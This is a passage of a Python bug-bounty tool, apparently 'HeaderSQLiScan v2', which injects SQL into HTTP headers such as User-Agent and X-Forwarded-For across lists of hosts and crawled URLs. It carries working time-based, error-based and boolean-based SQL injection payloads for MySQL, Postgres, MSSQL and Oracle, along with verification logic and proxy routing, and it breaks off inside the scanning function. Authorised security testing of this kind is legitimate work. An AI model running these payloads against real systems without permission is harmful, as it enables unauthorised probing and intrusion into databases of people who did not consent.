#!/usr/bin/env python3
"""
HeaderSQLiScan v2 — bug-bounty grade header-based SQLi scanner.

Hunting-first, evidence-first:
  * multi-path: /, /api, /v1, /v2, /api/v1, /api/v2 + common API paths, or any
    full URLs from a crawl/wayback list (--urls-file)
  * per-HOST sequential requests (all paths/headers/methods for one host run in
    one worker) so time-based timing is not skewed by parallel requests
  * --randomize (with optional --seed): shuffle host and job order like the
    original tool, while keeping each host sequential for timing stability
  * --proxy http://127.0.0.1:8080: route requests through Burp/ZAP/HTTP proxy
  * time-based verification: baseline / SLEEP6 / false-condition / SLEEP3 /
    SLEEP0, medians, proportionality; error-based with control + 3/8 payloads;
    simple boolean-based true/false pairs
  * FULL evidence capture:
      --capture-all  -> raw request+response for EVERY probe (0600 files, 0700 dir)
      --full-jsonl   -> response headers/bodies included in JSONL (opt-in)
      default        -> slim JSONL, raw evidence only for confirmed/error-probable
  * raw evidence includes a Burp-ready raw HTTP request (request line, Host,
    auth headers, body) plus response status/headers/body (--max-body)
  * --timestamp: append YYYYmmdd-HHMMSS to --out/--vuln/--leads filenames
  * auth secrets from files (--header-file, --cookie-file) to keep argv clean
  * --max-jobs base-request guard (default 200000) unless --force; dry-run shows the plan
  * DBMS: mysql, postgres, mssql, oracle; encoders: raw, url, double
  * config+coverage-aware resume from JSONL; rate delay/jitter; configurable methods/headers/paths

Usage:
  python3 header_sqli_power.py -f hosts.txt --paths /,/api,/v1,/v2 --capture-all
  python3 header_sqli_power.py -f hosts.txt --urls-file crawl_urls.txt \\
      --methods GET,POST --headers User-Agent,X-Forwarded-For,X-Real-IP \\
      --dbms mysql,postgres --time-based --error-based --capture-all --full-jsonl \\
      --proxy http://127.0.0.1:8080 --randomize --seed 1337
"""
import argparse
import hashlib
import json
import os
import random
import re
import statistics
import sys
import threading
import time
import urllib.parse
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

DEFAULT_PATHS = [
    "/", "/admin", "/v1", "/v2", "/api", "/login",
    "/auth", "/administrator", "/api/auth/login", "/api/config",
]
DEFAULT_METHODS = ["GET", "POST", "PUT", "OPTIONS", "HEAD", "PATCH"]
DEFAULT_HEADERS = [
    "User-Agent", "X-Forwarded-For", "X-Client-IP", "X-Real-IP",
    "X-Forwarded-Host", "X-Original-URL", "Referer", "Forwarded",
]
BASE_HEADERS = {
    "User-Agent": "normal-useragent",
    "X-Forwarded-For": "normal-xff",
    "X-Client-IP": "normal-clientip",
    "X-Real-IP": "1.2.3.4",
    "X-Forwarded-Host": "normal-host",
    "X-Original-URL": "/normal",
    "Referer": "https://example.com/normal",
    "Forwarded": "for=1.2.3.4",
    "X-Requested-With": "XMLHttpRequest",
    "Accept": "*/*",
}

DBMS_TIME = {
    "mysql": [
        'nvn"xor(if(now()=sysdate(),SLEEP({s}),0))xor"nvn',
        "'xor(if(now()=sysdate(),SLEEP({s}),0))xor'",
        "' AND (SELECT {s} FROM (SELECT(SLEEP({s})))x)-- ",
    ],
    "postgres": [
        "nvn'||(SELECT '' FROM pg_sleep({s}))||'nvn",
        "';SELECT pg_sleep({s})--",
    ],
    "mssql": [
        "nvn';WAITFOR DELAY '0:0:{s}'--",
        "nvn';IF (1=1) WAITFOR DELAY '0:0:{s}'--",
    ],
    "oracle": [
        "nvn'||dbms_pipe.receive_message('a',{s})||'nvn",
        "nvn' AND 1=dbms_pipe.receive_message('a',{s})--",
    ],
}
DBMS_FALSE = {
    "mysql": 'nvn"xor(if(1=2,SLEEP(6),0))xor"nvn',
    "postgres": "nvn'||(SELECT CASE WHEN 1=2 THEN (SELECT '' FROM pg_sleep(6)) ELSE '' END)||'nvn",
    "mssql": "nvn';IF (1=2) WAITFOR DELAY '0:0:6'--",
    "oracle": "nvn'||(SELECT CASE WHEN 1=2 THEN dbms_pipe.receive_message('a',6) ELSE 0 END FROM dual)||'nvn",
}
ERROR_PAYLOADS = ["'", '"', "')", "';", "\\", "' OR '1'='1", "' AND 1=1-- ", "' AND 1=2-- "]

# Simple boolean-based blind pairs (true, false, label).
# The first pair is the one from HackerOne #2597543 (User-Agent, MySQL/MariaDB).
BOOLEAN_PAIRS = [
    ("-5127 OR 2687=2687", "-5127 OR 2687=2688", "numeric-or-report"),
    ("' OR '1'='1", "' OR '1'='2", "single-quote-or"),
    ('" OR "1"="1', '" OR "1"="2', "double-quote-or"),
    ("') OR ('1'='1", "') OR ('1'='2", "paren-or"),
    ("1 OR 1=1", "1 OR 1=2", "numeric-1"),
]
IP_HEADERS = {"X-Forwarded-For", "X-Client-IP", "X-Real-IP"}
IP_PREFIX = "1.2.3.4"


def ip_prefixed(value):
    return IP_PREFIX + value


def time_variants(header, dbms):
    base_false = DBMS_FALSE[dbms]
    base = [(t, base_false, "standard") for t in DBMS_TIME[dbms]]
    if header in IP_HEADERS:
        ip = [(ip_prefixed(t), ip_prefixed(base_false), "ip-prefixed")
              for t in DBMS_TIME[dbms]]
        return ip + base
    return base


def error_payloads_for(header):
    base = list(ERROR_PAYLOADS)
    if header in IP_HEADERS:
        return [ip_prefixed(p) for p in base] + base
    return base


def boolean_pairs_for(header):
    base = list(BOOLEAN_PAIRS)
    if header in IP_HEADERS:
        ip = [(ip_prefixed(t), ip_prefixed(f), "ip-" + tag)
              for t, f, tag in BOOLEAN_PAIRS
              if tag in ("single-quote-or", "double-quote-or", "paren-or")]
        return ip + base
    return base


SQL_ERROR_RE = re.compile(
    r"(SQL syntax|mysql_|MariaDB|ORA-\d{4,5}|PostgreSQL|pg_query|SQLite|"
    r"unclosed quotation|ODBC|OLE DB|SQLSTATE|JDBC|Hibernate|Sequelize|"
    r"SQLAlchemy|syntax error|SQL command not properly ended|"
    r"quoted string not properly terminated|mysqli_|PDOException)",
    re.IGNORECASE,
)

PRINT_LOCK = threading.Lock()
WRITE_LOCK = threading.Lock()
REFLECT_CACHE = {}
REFLECT_LOCK = threading.Lock()
_SESSION_LOCAL = threading.local()


def get_session():
    """One requests.Session per worker thread (connection reuse, stateless cookies)."""
    session = getattr(_SESSION_LOCAL, "session", None)
    if session is None:
        session = requests.Session()
        _SESSION_LOCAL.session = session
    return session


def log(msg):
    with PRINT_LOCK:
        print(msg, flush=True)


def normalize_target(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if not line.startswith("http://") and not line.startswith("https://"):
        line = "https://" + line
    return line.rstrip("/")


def encode_value(value, encoder):
    if encoder == "url":
        return urllib.parse.quote(value, safe="")
    if encoder == "double":
        return urllib.parse.quote(urllib.parse.quote(value, safe=""), safe="")
    return value


def body_hash(resp):
    try:
        return hashlib.sha256(resp.content or b"").hexdigest()[:16]
    except Exception:
        return ""


REDIRECT_STATUSES = {301, 302, 303, 307, 308}
BLOCKED_STATUSES = {403}
RATE_LIMIT_STATUSES = {429}
UNAVAILABLE_STATUSES = {502, 503, 504}
NOT_FOUND_STATUSES = {404, 410}
AUTH_STATUSES = {401, 407}
METHOD_STATUSES = {405, 501}


def classify_result(result, args):
    """Reachability state for a probe result (not a detection verdict)."""
    if not result or not result.get("ok"):
        return "network-error"
    status = result.get("status")
    if status in BLOCKED_STATUSES:
        return "blocked"
    if status in RATE_LIMIT_STATUSES:
        return "rate-limited"
    if status in UNAVAILABLE_STATUSES:
        return "unavailable"
    if status is not None and 300 <= status < 400 and not getattr(args, "follow_redirects", False):
        return "redirect"
    if status in NOT_FOUND_STATUSES:
        return "not-found"
    if status in AUTH_STATUSES:
        return "auth-required"
    if status in METHOD_STATUSES:
        return "method-not-allowed"
    return "ok"


def slim_result(result):
    """Slim JSONL: no response bodies/headers and no request auth headers."""
    if not isinstance(result, dict):
        return result
    return {k: v for k, v in result.items()
            if k not in ("text", "headers", "req_headers", "req_body")}


def record_result(result, args):
    return result if args.full_jsonl else slim_result(result)


def get_proxies(args):
    if getattr(args, "proxy", None):
        return {"http": args.proxy, "https": args.proxy}
    return None


def build_config_hash(args, static_headers):
    """Hash request-shaping + detection settings that affect verdicts.

    Coverage flags (--all-time-templates/--all-error-payloads) and technique
    toggles are intentionally excluded; they are handled by mode/coverage keys.
    """
    material = {
        "static_headers": static_headers,
        "data": getattr(args, "data", None),
        "json_body": getattr(args, "json_body", None),
        "proxy": getattr(args, "proxy", None),
        "follow_redirects": bool(getattr(args, "follow_redirects", False)),
        "timeout": getattr(args, "timeout", 10.0),
        "verify_rounds": getattr(args, "verify_rounds", 5),
        "candidate_samples": getattr(args, "candidate_samples", 2),
        "candidate_baseline_samples": getattr(args, "candidate_baseline_samples", 1),
        "boolean_rounds": getattr(args, "boolean_rounds", 3),
        "candidate_delta": getattr(args, "candidate_delta", 3.5),
        "candidate_min": getattr(args, "candidate_min", 4.5),
        "confirm_delta": getattr(args, "confirm_delta", 3.5),
        "confirm_ratio": getattr(args, "confirm_ratio", 1.2),
        "negative_tolerance": getattr(args, "negative_tolerance", 1.5),
        "require_second_template": bool(getattr(args, "require_second_template", True)),
        "allow_status_change": bool(getattr(args, "allow_status_change", False)),
        "allow_dynamic_body": bool(getattr(args, "allow_dynamic_body", False)),
        "body_len_tolerance": getattr(args, "body_len_tolerance", 0.1),
    }
    blob = json.dumps(material, sort_keys=True, ensure_ascii=False, separators=(",", ":"))
    return hashlib.sha256(blob.encode("utf-8")).hexdigest()[:16]


def burp_request(method, url, req_headers, req_body):
    """Build a Burp Repeater-ready raw HTTP request."""
    parts = urllib.parse.urlsplit(url)
    path = parts.path or "/"
    if parts.query:
        path += "?" + parts.query
    lines = ["%s %s HTTP/1.1" % (method, path), "Host: %s" % parts.netloc]
    for k, v in (req_headers or {}).items():
        lines.append("%s: %s" % (k, v))
    if isinstance(req_body, dict):
        body = urllib.parse.urlencode(req_body)
    else:
        body = req_body or ""
    return "\n".join(lines) + "\n\n" + body


def timestamp_path(path, stamp):
    root, ext = os.path.splitext(path)
    return root + "-" + stamp + ext


def write_raw(args, method, url, req_headers, req_body, result):
    """Full raw evidence for a probe (--capture-all), mode 0600/dir 0700."""
    if not args.capture_all:
        return
    try:
        os.makedirs(args.evidence_dir, mode=0o700, exist_ok=True)
        try:
            os.chmod(args.evidence_dir, 0o700)
        except OSError:
            pass
        name = "%d_%d_%08x.txt" % (time.time_ns(), threading.get_ident(),
                                   random.randrange(1 << 32))
        path = os.path.join(args.evidence_dir, name)
        with WRITE_LOCK:
            with open(path, "w", encoding="utf-8") as fh:
                fh.write("BURP_REQUEST\n")
                fh.write(burp_request(method, url, req_headers, req_body))
                fh.write("\n\nRESPONSE\n")
                fh.write("ok=%s status=%s elapsed=%s len=%s hash=%s\n" % (
                    result.get("ok"), result.get("status"),
                    result.get("elapsed"), result.get("len"), result.get("hash")))
                for k, v in (result.get("headers") or {}).items():
                    fh.write("%s: %s\n" % (k, v))
                fh.write("\nbody=%s\n" % ((result.get("text") or "")[:args.max_body]))
            os.chmod(path, 0o600)
    except Exception as exc:
        log("[evidence] raw failed: %s" % exc)


def probe(url, method, header, value, static_headers, args, capture=False):
    headers = dict(BASE_HEADERS)
    headers.update(static_headers)
    headers[header] = value
    headers.setdefault("Cache-Control", "no-cache")
    headers.setdefault("Pragma", "no-cache")
    data = None
    if method in ("POST", "PUT", "PATCH"):
        if getattr(args, "json_body", None) is not None:
            data = args.json_body
            headers.setdefault("Content-Type", "application/json")
        elif getattr(args, "data", None) is not None:
            data = args.data
        else:
            data = {"test": "test"}
    need_capture = capture or args.capture_all or args.full_jsonl
    session = get_session()
    session.cookies.clear()
    started = time.monotonic()
    try:
        resp = session.request(
            method,
            url,
            headers=headers,
            data=data,
            timeout=args.timeout,
            verify=False,
            allow_redirects=args.follow_redirects,
            proxies=get_proxies(args),
        )
        elapsed = time.monotonic() - started
        text = ""
        if need_capture:
            try:
                text = resp.text[:args.max_body]
            except Exception:
                text = ""
        result = {
            "ok": True,
            "elapsed": round(elapsed, 4),
            "status": resp.status_code,
            "len": len(resp.content or b""),
            "hash": body_hash(resp),
            "text": text,
            "headers": dict(resp.headers) if need_capture else None,
            "req_headers": headers if need_capture else None,
            "req_body": data if need_capture else None,
        }
        write_raw(args, method, url, headers, data, result)
        return result
    except Exception as exc:
        result = {
            "ok": False,
            "elapsed": round(time.monotonic() - started, 4),
            "error": type(exc).__name__,
        }
        write_raw(args, method, url, headers, data, result)
        return result
    finally:
        try:
            session.cookies.clear()
        except Exception:
            pass
        if args.delay > 0:
            time.sleep(args.delay + random.uniform(0, max(0.0, args.jitter)))


def median(values):
    vals = [v for v in values if v is not None]
    return round(statistics.median(vals), 4) if vals else None


def detect_reflection(url, method, header, encoder, static_headers, args):
    """Return True if the response BODY reflects the injected header value.

    body_hash() only compares response bodies. A header-only echo (for example
    CDN/API-gateway headers such as x-amzn-remapped-x-forwarded-for) must not
    disable body-hash/boolean checks.
    """
    if getattr(args, "allow_dynamic_body", False):
        return False
    key = (url, method, header, encoder, getattr(args, "config_hash", ""))
    with REFLECT_LOCK:
        if key in REFLECT_CACHE:
            return REFLECT_CACHE[key]
    marker = "omp-refl-" + uuid.uuid4().hex[:8]
    r = probe(url, method, header, encode_value(marker, encoder),
              static_headers, args, capture=True)
    if not r.get("ok") or classify_result(r, args) != "ok":
        return False
    text = r.get("text") or ""
    reflected = marker in text
    with REFLECT_LOCK:
        REFLECT_CACHE[key] = reflected
    return reflected


def time_candidate(baseline, attack, args):
    if not baseline.get("ok") or not attack.get("ok"):
        return False
    return (
        attack["elapsed"] - baseline["elapsed"] >= args.candidate_delta
        and attack["elapsed"] >= args.candidate_min
    )


def candidate_gate(url, method, header, encoder, template, baseline, initial_attack,
                   static_headers, args):
    """Cheap two-stage gate before the 25-probe verification storm."""
    extra_attacks = max(0, getattr(args, "candidate_samples", 2))
    extra_bases = max(0, getattr(args, "candidate_baseline_samples", 1))
    if extra_attacks == 0 and extra_bases == 0:
        return "pass", None
    benign = encode_value(BASE_HEADERS[header], encoder)
    attack_value = encode_value(template.format(s=6), encoder)
    bases = [baseline.get("elapsed")]
    attacks = [initial_attack.get("elapsed")]
    samples = []
    for _ in range(extra_bases):
        r = probe(url, method, header, benign, static_headers, args)
        st = classify_result(r, args)
        samples.append({"kind": "baseline", "status": r.get("status"),
                        "elapsed": r.get("elapsed"), "state": st})
        if not r.get("ok") or st != "ok":
            return "blocked", {"state": st, "samples": samples,
                               "baseline": bases, "attack": attacks}
        bases.append(r.get("elapsed"))
    for _ in range(extra_attacks):
        r = probe(url, method, header, attack_value, static_headers, args)
        st = classify_result(r, args)
        samples.append({"kind": "attack", "status": r.get("status"),
                        "elapsed": r.get("elapsed"), "state": st})
        if not r.get("ok") or st != "ok":
            return "blocked", {"state": st, "samples": samples,
                               "baseline": bases, "attack": attacks}
        attacks.append(r.get("elapsed"))
    baseline_med = median(bases)
    attack_med = median(attacks)
    ok = (baseline_med is not None and attack_med is not None
          and attack_med - baseline_med >= args.candidate_delta
          and attack_med >= args.candidate_min)
    return ("pass" if ok else "fail"), {
        "state": "ok",
        "baseline": bases,
        "attack": attacks,
        "medians": {"baseline": baseline_med, "attack": attack_med},
        "samples": samples,
    }


def verify_time(url, method, header, dbms, encoder, static_headers, template, args,
                _second=False, false_template=None, alt_pair=None):
    names = ("baseline", "true6", "false6", "true3", "zero")
    series = {name: [] for name in names}
    meta_series = {name: [] for name in names}
    probe_states = []
    false_template = false_template if false_template is not None else DBMS_FALSE[dbms]
    for _ in range(max(1, args.verify_rounds)):
        benign = encode_value(BASE_HEADERS[header], encoder)
        probes = [
            ("baseline", benign),
            ("true6", encode_value(template.format(s=6), encoder)),
            ("false6", encode_value(false_template, encoder)),
            ("true3", encode_value(template.format(s=3), encoder)),
            ("zero", encode_value(template.format(s=0), encoder)),
        ]
        for name, value in probes:
            r = probe(url, method, header, value, static_headers, args)
            st = classify_result(r, args)
            if r.get("ok") and st == "ok":
                series[name].append(r["elapsed"])
                meta_series[name].append({
                    "elapsed": r.get("elapsed"),
                    "status": r.get("status"),
                    "hash": r.get("hash"),
                    "len": r.get("len"),
                })
            else:
                series[name].append(None)
                meta_series[name].append(None)
                probe_states.append(st)
    # Baseline stability needs >=3 samples even when verify-rounds is low.
    valid_baselines = len([x for x in meta_series["baseline"] if x])
    for _ in range(max(0, 3 - valid_baselines)):
        benign = encode_value(BASE_HEADERS[header], encoder)
        r = probe(url, method, header, benign, static_headers, args)
        st = classify_result(r, args)
        if r.get("ok") and st == "ok":
            series["baseline"].append(r["elapsed"])
            meta_series["baseline"].append({
                "elapsed": r.get("elapsed"),
                "status": r.get("status"),
                "hash": r.get("hash"),
                "len": r.get("len"),
            })
        else:
            series["baseline"].append(None)
            meta_series["baseline"].append(None)
            probe_states.append(st)
    m = {k: median(v) for k, v in series.items()}
    if any(m[k] is None for k in m):
        return "unverified-error", {
            "medians": m,
            "state": probe_states[0] if probe_states else "network-error",
            "states": sorted(set(probe_states)),
        }

    base_items = [x for x in meta_series["baseline"] if x]
    true_items = [x for x in meta_series["true6"] + meta_series["true3"] if x]
    baseline_statuses = {x["status"] for x in base_items}
    true_statuses = {x["status"] for x in true_items}
    baseline_hashes = {x["hash"] for x in base_items}
    true_hashes = {x["hash"] for x in true_items}
    baseline_lens = [x["len"] for x in base_items]

    require_status = not getattr(args, "allow_status_change", False)
    allow_dynamic_body = getattr(args, "allow_dynamic_body", False)
    status_ok = True
    if require_status:
        status_ok = (bool(base_items) and len(baseline_statuses) == 1
                     and true_statuses == baseline_statuses)

    baseline_dynamic = len(baseline_hashes) > 1
    reflected = False
    if not allow_dynamic_body and not baseline_dynamic:
        reflected = detect_reflection(url, method, header, encoder,
                                      static_headers, args)

    if allow_dynamic_body:
        body_check = "length"
        med_len = statistics.median(baseline_lens) if baseline_lens else 0
        tolerance = max(1.0, abs(getattr(args, "body_len_tolerance", 0.1)) * max(1, med_len))
        body_ok = bool(true_items) and all(
            abs(x["len"] - med_len) <= tolerance for x in true_items)
    elif baseline_dynamic:
        body_check = "skipped-dynamic"
        body_ok = True
    elif reflected:
        body_check = "skipped-reflected"
        body_ok = True
    else:
        body_check = "hash"
        body_ok = (bool(base_items) and len(baseline_hashes) == 1
                   and true_hashes <= baseline_hashes)

    delay_ok = (
        m["true6"] >= m["baseline"] + args.confirm_delta
        and m["true3"] >= m["baseline"] + args.confirm_ratio
        and m["false6"] <= m["baseline"] + args.negative_tolerance
        and m["zero"] <= m["baseline"] + args.negative_tolerance
        and m["true6"] > m["true3"]
    )
    meta = {
        "medians": m,
        "delay_ok": delay_ok,
        "status_ok": status_ok,
        "body_ok": body_ok,
        "body_check": body_check,
        "baseline_dynamic": baseline_dynamic,
        "reflected": reflected,
        "baseline_statuses": sorted(baseline_statuses),
        "true_statuses": sorted(true_statuses),
        "baseline_500": 500 in baseline_statuses,
        "baseline_hashes": sorted(baseline_hashes),
        "true_hashes": sorted(true_hashes),
        "baseline_lens": baseline_lens,
    }

    if not status_ok:
        return "unverified-status", meta
    if not delay_ok:
        return "candidate-false-positive", meta
    if not body_ok:
        return "unverified-body", meta

    if (getattr(args, "require_second_template", True)
            and not _second and not args.all_payloads):
        if alt_pair:
            alt, alt_false = alt_pair
            v2, m2 = verify_time(url, method, header, dbms, encoder,
                                 static_headers, alt, args, _second=True,
                                 false_template=alt_false)
            meta["second_template"] = alt
            meta["second_false_template"] = alt_false
            meta["second_verification"] = m2
            if v2 != "confirmed":
                meta["second_verdict"] = v2
                meta["second_state"] = (m2 or {}).get("state", "ok")
                if v2.startswith("unverified"):
                    meta["state"] = meta["second_state"]
                    return "unverified-second", meta
                if body_check.startswith("skipped"):
                    return "unverified-dynamic", meta
                return "candidate-false-positive", meta

    return "confirmed", meta


def error_hit(result):
    if not result.get("ok"):
        return False
    text = result.get("text") or ""
    hdrs = " ".join(f"{k}: {v}" for k, v in (result.get("headers") or {}).items())
    return bool(SQL_ERROR_RE.search(text) or SQL_ERROR_RE.search(hdrs))


def verify_error(url, method, header, encoder, static_headers, baseline, args,
                 payloads=None, control_value=None):
    if payloads is None:
        payloads = (ERROR_PAYLOADS if getattr(args, "all_error_payloads", False)
                    else ERROR_PAYLOADS[:3])
    control_value = control_value or "nvn"
    baseline_status = baseline.get("status")
    status_changed = False
    probe_statuses = []
    hits = 0
    samples = []
    probes_ok = 0
    probes_blocked = 0
    blocked_states = []
    control_checked = False
    control_hit = False
    control_state = None
    for payload in payloads:
        r = probe(url, method, header, encode_value(payload, encoder),
                  static_headers, args, capture=True)
        st = classify_result(r, args)
        valid = bool(r.get("ok")) and st == "ok"
        if valid:
            probes_ok += 1
            probe_statuses.append(r.get("status"))
            if r.get("status") != baseline_status:
                status_changed = True
        else:
            probes_blocked += 1
            blocked_states.append(st)
        hit = valid and error_hit(r) and not error_hit(baseline)
        samples.append({"payload": payload, "status": r.get("status"),
                        "elapsed": r.get("elapsed"), "state": st, "hit": hit})
        if not hit:
            continue
        hits += 1
        if not control_checked:
            control = probe(url, method, header, encode_value(control_value, encoder),
                            static_headers, args, capture=True)
            control_state = classify_result(control, args)
            control_hit = control_state == "ok" and error_hit(control)
            control_checked = True
            if control_state != "ok":
                return "unverified-error", {
                    "state": control_state,
                    "control_hit": False,
                    "control_state": control_state,
                    "hits": hits,
                    "payloads_tested": len(payloads),
                    "probes_ok": probes_ok,
                    "probes_blocked": probes_blocked,
                    "states": sorted(set(blocked_states + [control_state])),
                    "samples": samples,
                }
            if control_hit:
                return "clean", {
                    "state": "ok",
                    "control_hit": True,
                    "control_state": "ok",
                    "hits": hits,
                    "payloads_tested": len(payloads),
                    "probes_ok": probes_ok,
                    "probes_blocked": probes_blocked,
                    "states": sorted(set(blocked_states)),
                    "samples": samples,
                }
    if hits >= 2:
        return "error-probable", {
            "state": "ok",
            "control_hit": control_hit,
            "control_state": control_state,
            "hits": hits,
            "payloads_tested": len(payloads),
            "probes_ok": probes_ok,
            "probes_blocked": probes_blocked,
            "states": sorted(set(blocked_states)),
            "samples": samples,
        }
    if (hits == 1 and control_checked and control_state == "ok"
            and not control_hit):
        return "error-possible", {
            "state": "ok",
            "control_hit": False,
            "control_state": "ok",
            "hits": hits,
            "payloads_tested": len(payloads),
            "probes_ok": probes_ok,
            "probes_blocked": probes_blocked,
            "states": sorted(set(blocked_states)),
            "samples": samples,
        }
    if probes_ok == 0:
        return "untested", {
            "state": blocked_states[0] if blocked_states else "network-error",
            "control_hit": control_hit,
            "control_state": control_state,
            "hits": hits,
            "payloads_tested": len(payloads),
            "probes_ok": probes_ok,
            "probes_blocked": probes_blocked,
            "states": sorted(set(blocked_states)),
            "samples": samples,
        }
    if probes_blocked:
        return "untested", {
            "state": blocked_states[0],
            "control_hit": control_hit,
            "control_state": control_state,
            "hits": hits,
            "payloads_tested": len(payloads),
            "probes_ok": probes_ok,
            "probes_blocked": probes_blocked,
            "states": sorted(set(blocked_states)),
            "samples": samples,
        }
    if status_changed and not getattr(args, "allow_status_change", False):
        return "unverified-status", {
            "state": "ok",
            "status_changed": True,
            "baseline_status": baseline_status,
            "probe_statuses": sorted(set(probe_statuses)),
            "control_hit": control_hit,
            "control_state": control_state,
            "hits": hits,
            "payloads_tested": len(payloads),
            "probes_ok": probes_ok,
            "probes_blocked": probes_blocked,
            "states": [],
            "samples": samples,
        }
    return "clean", {
        "state": "ok",
        "status_changed": status_changed,
        "baseline_status": baseline_status,
        "probe_statuses": sorted(set(probe_statuses)),
        "control_hit": control_hit,
        "control_state": control_state,
        "hits": hits,
        "payloads_tested": len(payloads),
        "probes_ok": probes_ok,
        "probes_blocked": probes_blocked,
        "states": [],
        "samples": samples,
    }


def _same_response(a, b, args):
    if not a or not b:
        return False
    if a.get("status") != b.get("status"):
        if not getattr(args, "allow_status_change", False):
            return False
    if a.get("hash") == b.get("hash"):
        return True
    if getattr(args, "allow_dynamic_body", False):
        base = max(1, a.get("len") or 0)
        tol = max(1.0, abs(getattr(args, "body_len_tolerance", 0.1)) * base)
        return abs((a.get("len") or 0) - (b.get("len") or 0)) <= tol
    return False


def verify_boolean(url, method, header, encoder, static_headers, args, pairs=None):
    """Simple boolean-based blind check: true vs false payload pairs.

    Requires a stable baseline, a consistent true/false difference, and one
    side matching the baseline (the other differing). Never auto-confirms;
    returns 'boolean-probable' for --leads.
    """
    rounds = max(1, getattr(args, "boolean_rounds", 3))
    pairs = pairs if pairs is not None else BOOLEAN_PAIRS
    benign = encode_value(BASE_HEADERS[header], encoder)

    def brief(items):
        return [{"status": x.get("status"), "hash": x.get("hash"), "len": x.get("len")}
                for x in items]

    if not getattr(args, "allow_dynamic_body", False):
        if detect_reflection(url, method, header, encoder, static_headers, args):
            return "unverified-reflected", {
                "state": "ok",
                "reflected": True,
                "rounds": rounds,
                "pairs_tested": 0,
                "pairs_blocked": 0,
                "states": [],
            }
    matches = []
    pairs_tested = 0
    pairs_blocked = 0
    dynamic_pairs = 0
    blocked_states = []
    for true_p, false_p, tag in pairs:
        bases, trues, falses = [], [], []
        ok = True
        for _ in range(rounds):
            b = probe(url, method, header, benign, static_headers, args)
            t = probe(url, method, header, encode_value(true_p, encoder), static_headers, args)
            f = probe(url, method, header, encode_value(false_p, encoder), static_headers, args)
            results = (b, t, f)
            states = [classify_result(x, args) for x in results]
            if not all(x.get("ok") for x in results) or any(s != "ok" for s in states):
                blocked_states.extend(s for s in states if s != "ok")
                if not any(s != "ok" for s in states):
                    blocked_states.append("network-error")
                ok = False
                break
            bases.append(b)
            trues.append(t)
            falses.append(f)
        if ok and rounds == 1:
            b = probe(url, method, header, benign, static_headers, args)
            st = classify_result(b, args)
            if not b.get("ok") or st != "ok":
                blocked_states.append(st)
                ok = False
            else:
                bases.append(b)
        if not ok:
            pairs_blocked += 1
            continue
        pairs_tested += 1
        if not all(_same_response(bases[0], x, args) for x in bases[1:]):
            dynamic_pairs += 1
            continue
        if any(_same_response(t, f, args) for t, f in zip(trues, falses)):
            continue
        true_matches = all(_same_response(b, t, args) for b, t in zip(bases, trues))
        false_matches = all(_same_response(b, f, args) for b, f in zip(bases, falses))
        if true_matches == false_matches:
            continue
        baseline_statuses = sorted({x.get("status") for x in bases})
        true_statuses = sorted({x.get("status") for x in trues})
        false_statuses = sorted({x.get("status") for x in falses})
        status_changed = any(
            (t.get("status") != b.get("status") or f.get("status") != b.get("status"))
            for b, t, f in zip(bases, trues, falses)
        )
        body_diff = any(t.get("hash") != f.get("hash") for t, f in zip(trues, falses))
        if status_changed:
            match_basis = "status+body" if body_diff else "status"
        else:
            match_basis = "body"
        match = {
            "pair": tag,
            "true_payload": true_p,
            "false_payload": false_p,
            "rounds": rounds,
            "baseline": brief(bases),
            "true": brief(trues),
            "false": brief(falses),
            "baseline_statuses": baseline_statuses,
            "true_statuses": true_statuses,
            "false_statuses": false_statuses,
            "status_changed": status_changed,
            "match_basis": match_basis,
            "pairs_tested": pairs_tested,
            "pairs_blocked": pairs_blocked,
            "states": sorted(set(blocked_states)),
            "state": "ok",
        }
        matches.append(match)
        if not getattr(args, "all_boolean_pairs", False):
            return "boolean-probable", match
    if matches:
        meta = dict(matches[0])
        meta["pairs"] = matches
        meta["pairs_matched"] = len(matches)
        return "boolean-probable", meta
    base = {
        "rounds": rounds,
        "pairs_tested": pairs_tested,
        "pairs_blocked": pairs_blocked,
        "dynamic_pairs": dynamic_pairs,
        "states": sorted(set(blocked_states)),
    }
    if pairs_tested == 0:
        base["state"] = blocked_states[0] if blocked_states else "network-error"
        return "untested", base
    if pairs_blocked:
        base["state"] = blocked_states[0]
        return "untested", base
    if dynamic_pairs:
        base["state"] = "ok"
        return "unverified-dynamic", base
    base["state"] = "ok"
    return "clean", base


def scan_combination(url, method, header, dbms, encoder, static_headers, args, run_modes=None):
    records = []
    time_mode = args.time_based and (run_modes is None or "time" in run_modes)
    error_mode = (args.error_based and dbms == getattr(args, "primary_dbms", dbms)
                  and (run_modes is None or "error" in run_modes))
    boolean_mode = (getattr(args, "boolean_based", False)
                    and dbms == getattr(args, "primary_dbms", dbms)
                    and (run_modes is None or "boolean" in run_modes))
    if not time_mode and not error_mode and not boolean_mode:
        return records
    baseline = probe(
        url, method, header, encode_value(BASE_HEADERS[header], encoder),
        static_headers, args, capture=args.error_based,
    )
    baseline_state = classify_result(baseline, args)
    if baseline_state != "ok":
        records.append({
            "mode": "precheck", "url": url, "method": method, "header": header,
            "dbms": dbms, "encoder": encoder, "payload": None,
            "baseline": record_result(baseline, args), "attack": None,
            "baseline_status": baseline.get("status"),
            "baseline_500": baseline.get("status") == 500,
            "state": baseline_state, "verdict": "untested",
            "reason": "baseline-" + baseline_state,
            "coverage": "none", "config": getattr(args, "config_hash", ""),
        })
        return records
    if time_mode:
        variants = time_variants(header, dbms)
        selected = variants if args.all_payloads else variants[:1]
        for idx, (template, false_template, variant) in enumerate(selected):
            attack_value = encode_value(template.format(s=6), encoder)
            attack = probe(url, method, header, attack_value, static_headers, args)
            attack_state = classify_result(attack, args)
            verdict = "clean"
            verification = None
            state = "ok"
            alt_pair = None
            if (getattr(args, "require_second_template", True)
                    and not args.all_payloads):
                alt = next((v for v in variants if v[0] != template), None)
                if alt:
                    alt_pair = (alt[0], alt[1])
            if not attack.get("ok") or attack_state != "ok":
                verdict = "untested"
                state = attack_state
                reason = "attack-" + attack_state
            elif time_candidate(baseline, attack, args):
                gate_status, gate_meta = candidate_gate(
                    url, method, header, encoder, template, baseline, attack,
                    static_headers, args)
                if gate_status == "blocked":
                    verdict = "untested"
                    state = gate_meta.get("state", "network-error")
                    reason = "candidate-gate-" + state
                    verification = gate_meta
                elif gate_status == "fail":
                    verdict = "candidate-false-positive"
                    state = "ok"
                    reason = "candidate-gate"
                    verification = gate_meta
                else:
                    verdict, verification = verify_time(
                        url, method, header, dbms, encoder, static_headers, template,
                        args, false_template=false_template, alt_pair=alt_pair)
